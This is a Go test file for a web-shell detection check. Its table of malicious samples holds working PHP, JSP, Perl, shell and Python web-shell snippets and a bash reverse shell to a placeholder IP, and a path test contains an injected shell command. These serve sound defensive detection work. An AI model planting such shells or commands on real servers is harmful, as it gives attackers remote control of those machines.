package webshell

import (
	"context"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// Malicious samples: typical web shells, reduced to the lines that matter.
var malicious = []struct {
	name, path, content, rule string
}{
	{"china chopper", "/var/www/html/x.php", `<?php @eval($_POST['pass']);?>`, "eval-request"},
	{"assert request", "/var/www/html/a.php", "<?php\nassert($_REQUEST[\"c\"]);\n", "eval-request"},
	{"eval base64 request", "/var/www/html/b.php", `<?php eval(base64_decode($_POST['z0'])); ?>`, "eval-request"},
	{"system get", "/var/www/html/cmd.php", `<?php if(isset($_GET['cmd'])){ system($_GET['cmd']); } ?>`, "exec-request"},
	{"shell_exec cookie", "/srv/www/site/s.php", `<?php echo shell_exec( $_COOKIE["c"] );`, "exec-request"},
	{"passthru header", "/var/www/html/h.php", `<?php passthru($_SERVER['HTTP_X_CMD']);`, "exec-request"},
	{"backtick", "/var/www/html/t.php", "<?php echo `$_GET[c]`; ?>", "backtick-request"},
	{"request callable", "/var/www/html/f.php", `<?php $_GET['f']($_GET['a']); ?>`, "request-call"},
	{"two step", "/var/www/html/two.php", "<?php\n$c = $_REQUEST['c'];\n\necho '<pre>';\nsystem($c);\n", "request-var-exec"},
	{"two step backtick", "/var/www/html/bt.php", "<?php $c=$_COOKIE[\"c\"]; echo `$c`;", "request-var-exec"},
	{"preg e", "/var/www/html/p.php", `<?php preg_replace("/.*/e", $_POST['code'], "x"); ?>`, "preg-e-request"},
	{"create_function", "/var/www/html/cf.php", `<?php $f = create_function('', $_POST['x']); $f();`, "create-function-request"},
	{"eval gzinflate", "/var/www/html/wp-content/themes/t/functions.php", `<?php eval(gzinflate(base64_decode('7b0HYBxJliUmL23Kl')));`, "eval-decode"},
	{"eval str_rot13", "/var/www/html/r.php", `<?php @eval(str_rot13('riny($_CBFG[1]);'));`, "eval-decode"},
	{"wso marker", "/var/www/html/wso.php", "<?php\n$auth_pass = \"\";\n$default_action = 'FilesMan';\n", "shell-marker"},
	{"c99 marker", "/var/www/html/c.php", "<?php // c99shell v. 1.0\n", "shell-marker"},
	{"b374k marker", "/var/www/html/b374k.php", "<?php $GLOBALS['module']['b374k'] = 1;\n", "shell-marker"},
	{"variable function", "/var/www/html/v.php", "<?php $a = 'sys'.'tem'; $a($_GET['c']);", "dynamic-call-request"},
	{"variable function decoded", "/var/www/html/v2.php", "<?php $x=$_COOKIE; $f=\"assert\"; $f(base64_decode($_POST['z']));", "dynamic-call-request"},
	{"code after block comment", "/var/www/html/cm.php", "<?php\n/*x*/@eval($_POST[1]);\n", "eval-request"},
	{"code after doc block end", "/var/www/html/cm2.php", "<?php\n/**\n * Plugin Name: Hello\n */ @eval($_POST[1]);\n", "eval-request"},
	{"multi line", "/var/www/html/ml.php", "<?php\neval(\n  $_POST['x']\n);\n", "eval-request"},
	{"minified one line", "/var/www/html/min.php", "<?php " + strings.Repeat("$a=1;", 20000) + "@system($_GET['x']);", "exec-request"},
	{"call_user_func request", "/var/www/html/cu.php", `<?php @call_user_func($_GET['f'], $_GET['a']);`, "callback-request"},
	{"array_map request", "/var/www/html/am.php", `<?php array_map($_POST['f'], array($_POST['c']));`, "callback-request"},
	{"usort request callback", "/var/www/html/us.php", `<?php $a = array($_POST['c'], 1); usort($a, $_POST['f']);`, "callback-request"},
	{"phtml", "/var/www/html/img.phtml", `<?php system($_GET[0]); ?>`, "exec-request"},
	{"inc with php tag", "/var/www/html/lib/x.inc", `<?php eval($_POST[1]);`, "eval-request"},
	{"jsp exec", "/var/lib/tomcat9/webapps/ROOT/cmd.jsp", `<% Process p = Runtime.getRuntime().exec(request.getParameter("cmd")); %>`, "jsp-exec-request"},
	{"jsp processbuilder", "/var/lib/tomcat9/webapps/ROOT/pb.jsp", `<% new ProcessBuilder(new String[]{"sh","-c",request.getParameter("c")}).start(); %>`, "jsp-processbuilder-request"},
	{"jsp behinder", "/var/lib/tomcat9/webapps/ROOT/shell.jsp", `<%@page import="java.util.*,javax.crypto.*"%><%!class U extends ClassLoader{U(ClassLoader c){super(c);}public Class g(byte []b){return super.defineClass(b,0,b.length);}}%><%Cipher c=Cipher.getInstance("AES");c.init(2,new javax.crypto.spec.SecretKeySpec(k.getBytes(),"AES"));new U(this.getClass().getClassLoader()).g(c.doFinal(new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine()))).newInstance().equals(pageContext);%>`, "jsp-class-loader"},
	{"perl cgi", "/var/www/cgi-bin/x.pl", "#!/usr/bin/perl\nprint \"Content-type: text/plain\\n\\n\";\nsystem($ENV{'QUERY_STRING'});\n", "cgi-exec-query"},
	{"sh cgi", "/var/www/cgi-bin/q.sh", "#!/bin/sh\necho Content-type: text/plain\necho\neval $QUERY_STRING\n", "cgi-exec-query"},
	{"python cgi", "/usr/lib/cgi-bin/c.py", "#!/usr/bin/python3\nimport cgi, os\nform = cgi.FieldStorage()\nos.system(form.getvalue('c'))\n", "cgi-exec-query"},
	{"cgi reverse shell", "/var/www/html/status.cgi", "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n", "cmd-reverse-shell"},
}

func TestMalicious(t *testing.T) {
	for _, tt := range malicious {
		t.Run(tt.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File(tt.path, tt.content, 0o644)
			if strings.HasPrefix(tt.path, "/usr/lib/cgi-bin") {
				fs.File("/etc/apache2/conf-available/serve-cgi-bin.conf", "<IfModule mod_alias.c>\n\tScriptAlias /cgi-bin/ /usr/lib/cgi-bin/\n</IfModule>\n", 0o644)
			}
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, check.Suspicious, tt.path)
			if !strings.Contains(f.Evidence["patterns"], tt.rule+" (line ") {
				t.Errorf("patterns = %q, want rule %s", f.Evidence["patterns"], tt.rule)
			}
			if f.Key != tt.path || f.Fingerprint == "" || f.Evidence["modified"] == "" || f.Verify == "" || f.Benign == "" {
				t.Errorf("incomplete finding: %+v", f)
			}
			for _, v := range f.Evidence {
				if strings.Contains(v, "$_") || strings.Contains(v, "getRuntime") {
					t.Errorf("evidence must not contain file content: %q", v)
				}
			}
		})
	}
}

func TestLineNumber(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/var/www/html/x.php", "<?php\n// a\n// b\n@eval($_POST['x']);\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "/var/www/html/x.php")
	if f.Evidence["patterns"] != "eval-request (line 4)" {
		t.Errorf("patterns = %q", f.Evidence["patterns"])
	}
}

func TestUploadDirs(t *testing.T) {
	tests := []struct {
		path, content string
		want          check.Severity // -1: no finding
	}{
		{"/var/www/html/wp-content/uploads/2026/12/image.php", "<?php echo 'hi'; ?>", check.Suspicious},
		{"/var/www/html/wp-content/uploads/2026/12/x.php.jpg", "<?php echo 'hi'; ?>", -1},
		{"/var/www/html/uploads/avatar.phtml", "<?php include 'a.php';", check.Suspicious},
		{"/var/www/html/images/logo.php", "<?php echo 1;", check.Suspicious},
		{"/var/www/drupal/sites/default/files/x.php", "<?php echo 1;", check.Suspicious},
		// "Silence is golden" index files that WordPress and plugins create.
		{"/var/www/html/wp-content/uploads/index.php", "<?php\n// Silence is golden.\n", -1},
		{"/var/www/html/wp-content/uploads/wc-logs/index.php", "<?php // Silence is golden ?>", -1},
		{"/var/www/html/wp-content/uploads/x/index.php", "<?php\n/**\n * Nothing to see here.\n */\nheader('HTTP/1.0 403 Forbidden');\nexit;\n", -1},
		{"/var/www/html/wp-content/uploads/y/index.php", "<?php die(); ?>", -1},
		{"/var/www/html/wp-content/uploads/z/index.php", "<?php\n# Silence\nhttp_response_code(404);\n", -1},
		// Not upload directories.
		{"/var/www/html/wp-content/plugins/foo/foo.php", "<?php echo 1;", -1},
		{"/var/www/html/myimages.php", "<?php echo 1;", -1},
	}
	for _, tt := range tests {
		t.Run(tt.path, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File(tt.path, tt.content, 0o644)
			got := checktest.Run(t, Check{}, fs.Context())
			if tt.want < 0 {
				if len(got) != 0 {
					t.Errorf("want no findings:\n%s", checktest.Dump(got))
				}
				return
			}
			f := checktest.Want(t, got, tt.want, tt.path)
			if f.Evidence["upload directory"] == "" {
				t.Errorf("missing upload directory evidence: %+v", f.Evidence)
			}
		})
	}
}

// benign is legitimate code that must not be reported.
var benign = []struct{ name, path, content string }{
	{"wordpress index", "/var/www/html/index.php", "<?php\n/**\n * Front to the WordPress application. This file doesn't do anything, but loads\n * wp-blog-header.php which does and tells WordPress to load the theme.\n *\n * @package WordPress\n */\n\n/**\n * Tells WordPress to load the WordPress theme and output it.\n *\n * @var bool\n */\ndefine( 'WP_USE_THEMES', true );\n\n/** Loads the WordPress Environment and Template */\nrequire __DIR__ . '/wp-blog-header.php';\n"},
	{"form handling", "/var/www/html/contact.php", "<?php\n$name = htmlspecialchars($_POST['name'] ?? '');\n$mail = filter_var($_POST['email'], FILTER_VALIDATE_EMAIL);\nif ($mail) { mail('me@example.com', 'Contact', $name); }\n"},
	{"pdo exec", "/var/www/html/db.php", "<?php\n$pdo = new PDO($dsn);\n$pdo->exec($_POST['sql']);\n$db::exec($_GET['x']);\n"},
	{"base64 without eval", "/var/www/html/img.php", "<?php\nheader('Content-Type: image/png');\necho base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==');\n"},
	{"exec with constant", "/var/www/html/thumb.php", "<?php\n$out = [];\nexec('convert ' . escapeshellarg($file) . ' -resize 100x100 thumb.png', $out);\n$id = $_GET['id'];\necho intval($id);\n"},
	{"request var used safely", "/var/www/html/view.php", "<?php\n$page = $_GET['page'];\n$allowed = ['a','b'];\nif (in_array($page, $allowed)) { include __DIR__ . \"/pages/$page.php\"; }\n$data = json_decode($payload);\n"},
	{"preg_replace without e", "/var/www/html/slug.php", "<?php\n$slug = preg_replace('/[^a-z0-9]+/i', '-', $_GET['title']);\n$x = preg_replace(\"#<script(.*?)>#is\", '', $_POST['body']);\n"},
	{"markdown backticks in doc comment", "/var/www/html/doc.php", "<?php\n/**\n * Adds magic quotes to `$_GET`, `$_POST`, `$_COOKIE`, and `$_SERVER`.\n */\n// see `$_REQUEST`\nfunction x() {}\n"},
	{"callback with sanitized input", "/var/www/html/cb.php", "<?php\n$value = $sanitize(wp_unslash($_POST['v']));\n$_REQUEST = array_merge($_GET, $_POST);\n"},
	{"sql backticks", "/var/www/html/sql.php", "<?php\n$q = \"SELECT * FROM `\" . $_GET['t'] . \"` WHERE 1\";\n"},
	{"eval in comment-free js string", "/var/www/html/page.php", "<?php ?>\n<script>var x = JSON.parse(data); // never eval(data)\n</script>\n"},
	{"long base64 without eval", "/var/www/html/logo.php", "<?php\n$logo = 'data:image/png;base64," + strings.Repeat("QUJD", 400) + "';\necho \"<img src='$logo'>\";\n"},
	{"phpmyadmin style", "/var/www/html/pma/index.php", "<?php\ndeclare(strict_types=1);\nuse PhpMyAdmin\\Common;\nif (! defined('ROOT_PATH')) { define('ROOT_PATH', __DIR__ . DIRECTORY_SEPARATOR); }\nrequire_once ROOT_PATH . 'libraries/constants.php';\n$token = $_POST['token'] ?? $_GET['token'] ?? '';\nCommon::run();\n"},
	{"callback from code", "/var/www/html/cb.php", "<?php\n$out = array_map('trim', $_POST['tags']);\ncall_user_func($this->cb, $_GET['x']);\nusort($items, array($this, 'cmp'));\n$f = array_filter($_POST['ids'], 'is_numeric');\n"},
	{"html file", "/var/www/html/index.html", "<html><body><?php system($_GET['c']); ?></body></html>"},
	{"inc without php tag", "/var/www/html/menu.inc", "eval($_POST[1]);"},
	{"python outside cgi-bin", "/var/www/app/manage.py", "import os\nos.system(request.args.get('c'))\n"},
	{"tomcat example", "/var/lib/tomcat9/webapps/examples/jsp/num/numguess.jsp", "<%@ page import = \"num.NumberGuessBean\" %>\n<jsp:useBean id=\"numguess\" class=\"num.NumberGuessBean\" scope=\"session\"/>\n<jsp:setProperty name=\"numguess\" property=\"*\"/>\n<% String guess = request.getParameter(\"guess\"); %>\n"},
	{"debian printenv cgi", "/usr/lib/cgi-bin/printenv.pl", "#!/usr/bin/perl\nprint \"Content-type: text/plain; charset=iso-8859-1\\n\\n\";\nforeach my $var (sort(keys(%ENV))) {\n    my $val = $ENV{$var};\n    $val =~ s|\\n|\\\\n|g;\n    print \"${var}=\\\"${val}\\\"\\n\";\n}\n"},
	{"cgi query parsing", "/var/www/cgi-bin/q.sh", "#!/bin/sh\nNAME=$(echo \"$QUERY_STRING\" | sed 's/[^a-z]//g')\necho \"Content-type: text/plain\"\necho\necho \"Hello $NAME\"\n"},
}

func TestHtaccess(t *testing.T) {
	bad := map[string]string{
		"/var/www/html/wp-content/uploads/2026/12/.htaccess": "AddType application/x-httpd-php .jpg\n",
		"/var/www/html/images/.htaccess":                     "# x\nAddHandler application/x-httpd-php .png .gif\n",
		"/var/www/html/files/.htaccess":                      "<FilesMatch \"\\.(jpe?g|png)$\">\n  SetHandler application/x-httpd-php\n</FilesMatch>\n",
	}
	good := map[string]string{
		"/var/www/html/.htaccess":                     "# BEGIN WordPress\nRewriteEngine On\nRewriteRule ^index\\.php$ - [L]\n# END WordPress\nAddHandler application/x-httpd-php81 .php\n",
		"/var/www/html/old/.htaccess":                 "AddType application/x-httpd-php .html .htm\n",
		"/var/www/html/wp-content/uploads/.htaccess":  "# Wordfence\n<Files *.php>\nphp_flag engine off\n</Files>\n<FilesMatch \"\\.(jpg|png)$\">\nSetHandler none\n</FilesMatch>\n",
		"/var/www/html/wp-content/uploads2/.htaccess": "#AddType application/x-httpd-php .jpg\n",
	}
	fs := checktest.NewFS(t)
	for p, c := range bad {
		fs.File(p, c, 0o644)
	}
	for p, c := range good {
		fs.File(p, c, 0o644)
	}
	got := checktest.Run(t, Check{}, fs.Context())
	for p := range bad {
		f := checktest.Want(t, got, check.Suspicious, p)
		if f.Evidence["line"] == "" || f.Verify == "" {
			t.Errorf("incomplete: %+v", f)
		}
	}
	if len(got) != len(bad) {
		t.Errorf("want %d findings:\n%s", len(bad), checktest.Dump(got))
	}
}

func TestVerifyQuotesPath(t *testing.T) {
	fs := checktest.NewFS(t)
	p := "/var/www/html/a b;touch x/c'd.php"
	fs.File(p, `<?php eval($_POST[1]);`, 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, p)
	if !strings.HasPrefix(f.Verify, "sudo ls -la "+check.Quote(p)+"; ") || !strings.HasSuffix(f.Verify, check.Quote(p)+" | cut -c1-200 | head -20") {
		t.Errorf("verify does not quote the path: %s", f.Verify)
	}
}

func TestBenign(t *testing.T) {
	for _, tt := range benign {
		t.Run(tt.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File(tt.path, tt.content, 0o644)
			fs.File("/etc/apache2/conf-available/serve-cgi-bin.conf", "\tScriptAlias /cgi-bin/ /usr/lib/cgi-bin/\n", 0o644)
			got := checktest.Run(t, Check{}, fs.Context())
			if len(got) != 0 {
				t.Errorf("want no findings:\n%s", checktest.Dump(got))
			}
		})
	}
}

func TestObfuscatedReview(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/var/www/html/wp-content/themes/t/license.php", "<?php\n$k = '"+strings.Repeat("aGVsbG8g", 200)+"';\n$f = 'ba'.'se64_decode';\neval($f($k));\n", 0o644)
	fs.File("/var/www/html/chr.php", "<?php\n$f = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109).chr(40).chr(41).chr(59);\nassert($f);\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "license.php")
	checktest.Want(t, got, check.Review, "chr.php")
	checktest.None(t, got, check.Suspicious)
}

func TestPackageOwnedSkipped(t *testing.T) {
	fs := checktest.NewFS(t)
	// An unchanged package file is skipped even if it matched a rule ...
	fs.File("/usr/share/nginx/html/tool.php", `<?php system($_GET['c']);`, 0o644).Owned("/usr/share/nginx/html/tool.php", "sometool", "")
	// ... a changed one is examined.
	fs.File("/usr/share/nginx/html/index.php", `<?php system($_GET['c']);`, 0o644).Owned("/usr/share/nginx/html/index.php", "nginx", "0123456789abcdef0123456789abcdef")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.NoneAbout(t, got, check.Info, "tool.php")
	checktest.Want(t, got, check.Suspicious, "/usr/share/nginx/html/index.php")
}

func TestConfiguredRoots(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/nginx/sites-available/shop", "server {\n  listen 80;\n  # root /ignored;\n  root /home/shop/public_html;\n  location /static/ { alias \"/data/static/\"; }\n  location /v { root $document_root/v; }\n}\n", 0o644)
	fs.Symlink("../sites-available/shop", "/etc/nginx/sites-enabled/shop")
	fs.File("/etc/httpd/conf/httpd.conf", "DocumentRoot \"/data/www\"\nAlias /icons/ \"/usr/share/httpd/icons/\"\nScriptAlias /cgi-bin/ \"/data/cgi/\"\n#DocumentRoot /nope\n", 0o644)
	fs.File("/home/shop/public_html/x.php", `<?php eval($_POST[1]);`, 0o644)
	fs.File("/data/static/y.php", `<?php eval($_POST[1]);`, 0o644)
	fs.File("/data/www/z.php", `<?php eval($_POST[1]);`, 0o644)
	fs.File("/data/cgi/c.sh", "#!/bin/sh\neval $QUERY_STRING\n", 0o755)
	fs.File("/nope/n.php", `<?php eval($_POST[1]);`, 0o644)
	fs.File("/ignored/n.php", `<?php eval($_POST[1]);`, 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	for _, p := range []string{"/home/shop/public_html/x.php", "/data/static/y.php", "/data/www/z.php", "/data/cgi/c.sh"} {
		checktest.Want(t, got, check.Suspicious, p)
	}
	checktest.NoneAbout(t, got, check.Info, "/nope/")
	checktest.NoneAbout(t, got, check.Info, "/ignored/")
}

func TestParseRoots(t *testing.T) {
	nginx := "server {\n\troot /var/www/html;\n\tlocation /x { alias /srv/x/; }\n\troot   \"/srv/q\" ;\n\troot $base/sub;\n}\n"
	if got := joinRoots(parseRoots(nginx, false)); got != "/var/www/html /srv/x /srv/q" {
		t.Errorf("nginx: %q", got)
	}
	// Debian's default Apache site and Rocky's httpd.conf excerpts.
	apache := "<VirtualHost *:80>\n\tServerAdmin webmaster@localhost\n\tDocumentRoot /var/www/html\n\tErrorLog ${APACHE_LOG_DIR}/error.log\n</VirtualHost>\nAlias /icons/ \"/usr/share/httpd/icons/\"\nScriptAlias /cgi-bin/ \"/var/www/cgi-bin/\"\nAliasMatch ^/x/(.*) /srv/x/$1\n    # DocumentRoot /commented\n"
	if got := joinRoots(parseRoots(apache, true)); got != "/var/www/html /usr/share/httpd/icons /var/www/cgi-bin(cgi)" {
		t.Errorf("apache: %q", got)
	}
}

func joinRoots(ds []confDir) string {
	var s []string
	for _, d := range ds {
		if d.cgi {
			d.path += "(cgi)"
		}
		s = append(s, d.path)
	}
	return strings.Join(s, " ")
}

func TestTooBroadRoot(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/nginx/conf.d/bad.conf", "server { root /; }\nserver { root /usr/share; }\n", 0o644)
	fs.File("/usr/share/doc/x.php", `<?php eval($_POST[1]);`, 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	if len(got) != 0 {
		t.Errorf("too-broad roots must not be walked:\n%s", checktest.Dump(got))
	}
}

func TestPregEval(t *testing.T) {
	for pat, want := range map[string]bool{"/.*/e": true, "#x#ie": true, "/a/i": false, "(x)e": true, "{x}se": true, "/e/": false, "abc": false, "/x/": false} {
		if got := pregEval([]byte(pat)); got != want {
			t.Errorf("pregEval(%q) = %v", pat, got)
		}
	}
}

// TestCorpus examines a directory of real-world benign code (for example a
// WordPress or phpMyAdmin tree) and fails on any finding. Set
// SPOOR_WEBSHELL_CORPUS to run it.
func TestCorpus(t *testing.T) {
	dir := os.Getenv("SPOOR_WEBSHELL_CORPUS")
	if dir == "" {
		t.Skip("SPOOR_WEBSHELL_CORPUS not set")
	}
	n, bad := 0, 0
	err := filepath.WalkDir(dir, func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() || !d.Type().IsRegular() {
			return nil
		}
		l, ok := classify(p, false)
		if !ok {
			return nil
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return nil
		}
		if len(b) > maxRead {
			b = b[:maxRead]
		}
		n++
		if l == langHtaccess {
			if line, bad := htaccessPHP(b); bad {
				t.Errorf("%s: .htaccess runs pictures as PHP: %s", p, line)
			}
			return nil
		}
		res := analyze(l, b)
		up := l == langPHP && phpExt[strings.ToLower(filepath.Ext(p))] && uploadDir(p) != "" && !trivialPHP(b)
		if len(res.hits) > 0 || up {
			bad++
			var rules []string
			for _, h := range res.hits {
				rules = append(rules, h.rule)
			}
			t.Errorf("%s: strong=%v upload=%v %v", p, res.strong(), up, rules)
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	t.Logf("examined %d scripts, %d flagged", n, bad)
}

func TestCancel(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/var/www/html/x.php", `<?php eval($_POST[1]);`, 0o644)
	ctx := fs.Context()
	c, cancel := context.WithCancel(context.Background())
	cancel()
	ctx.Context = c
	if _, err := (Check{}).Run(ctx); err == nil {
		t.Errorf("want an error after cancellation")
	}
}

func TestNoPackageDB(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.NoPackageDB()
	fs.File("/var/www/html/x.php", `<?php eval($_POST[1]);`, 0o644)
	fs.File("/var/www/html/ok.php", `<?php echo 1;`, 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/var/www/html/x.php")
	if len(got) != 1 {
		t.Errorf("want one finding:\n%s", checktest.Dump(got))
	}
}

func TestSymlinkedRoot(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/data/site/x.php", `<?php eval($_POST[1]);`, 0o644)
	fs.Symlink("/data/site", "/var/www")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/data/site/x.php")
}

// FuzzAnalyze runs every rule set and the configuration parsers over
// arbitrary input: no panics, line numbers inside the file.
func FuzzAnalyze(f *testing.F) {
	for _, m := range malicious {
		f.Add(m.content)
	}
	f.Add("AddType application/x-httpd-php .jpg\n<FilesMatch \"\\.png$\">SetHandler php</FilesMatch>")
	f.Add("server { root /var/www; }\nDocumentRoot \"/srv\"\n/* x\n")
	f.Fuzz(func(t *testing.T, s string) {
		b := []byte(s)
		lines := strings.Count(s, "\n") + 1
		for _, l := range []lang{langPHP, langJSP, langCGI} {
			for _, h := range analyze(l, b).hits {
				if h.line < 1 || h.line > lines {
					t.Fatalf("line %d outside 1..%d", h.line, lines)
				}
			}
		}
		htaccessPHP(b)
		trivialPHP(b)
		parseRoots(s, true)
		parseRoots(s, false)
		uploadDir(s)
		pregEval(b)
	})
}
